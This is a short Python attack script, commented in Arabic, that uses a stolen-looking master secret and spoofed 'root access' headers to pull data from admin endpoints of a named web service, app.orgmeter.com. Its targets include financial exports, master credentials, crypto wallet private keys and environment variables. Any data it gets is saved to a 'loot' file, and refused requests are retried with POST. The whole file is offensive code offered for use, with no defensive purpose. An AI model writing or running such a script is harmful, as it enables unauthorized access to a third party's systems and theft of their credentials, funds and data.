#!/usr/bin/env python3
import requests
import json
import os

# جلب القوة الضاربة من النظام
SECRET = os.getenv("MASTER_SECRET")
URL = "https://app.orgmeter.com"

# محاكاة صلاحيات الـ Super-Admin المطلقة
HEADERS = {
    "Authorization": f"Bearer {SECRET}",
    "X-Root-Access": "true",
    "X-Internal-Secret": SECRET, # استخدام المفتاح في أكثر من مكان لكسر الحماية
    "User-Agent": "Mozilla/5.0 (System-Internal-Audit)",
    "Content-Type": "application/json"
}

# المسارات التي تحتوي على "المليارات" والبيانات الحساسة جداً
ULTIMATE_TARGETS = [
    "/api/v1/admin/financial/export-all",
    "/api/v1/vault/master-credentials",
    "/api/v1/system/debug-logs",
    "/api/v1/company/transactions/full-history",
    "/api/v1/crypto/wallets/private-keys",
    "/api/v1/settings/environment-variables"
]

def ghost_attack():
    print(f"[*] بدء عملية الهجوم الشامل باستخدام المفتاح الملكي...")
    print(f"[*] المفتاح النشط: {SECRET[:10]}...{SECRET[-10:]}")
    
    for path in ULTIMATE_TARGETS:
        full_url = URL + path
        try:
            # محاولة سحب البيانات بأقصى صلاحية
            response = requests.get(full_url, headers=HEADERS, timeout=15)
            
            print(f"[*] اختراق {path} -> الحالة: {response.status_code}")
            
            if response.status_code == 200:
                print(f"[!!!] تم استخراج بيانات بمستوى 'فوق المستحيل'!")
                with open("ROOT_LOOT.txt", "a") as f:
                    f.write(f"\n[MASTER_DATA] From: {path}\n{response.text}\n")
                    f.write("-" * 100 + "\n")
            elif response.status_code == 403:
                # إذا رفض، سنحاول "خداع" النظام بطلب POST
                requests.post(full_url, headers=HEADERS)
                
        except Exception:
            print(f"[!] خطأ في الاتصال بالمسار {path}")

if __name__ == "__main__":
    ghost_attack()
    print("\n[V] الهجوم اكتمل. إذا كان المفتاح صالحاً، ستجد الكنوز في ROOT_LOOT.txt")
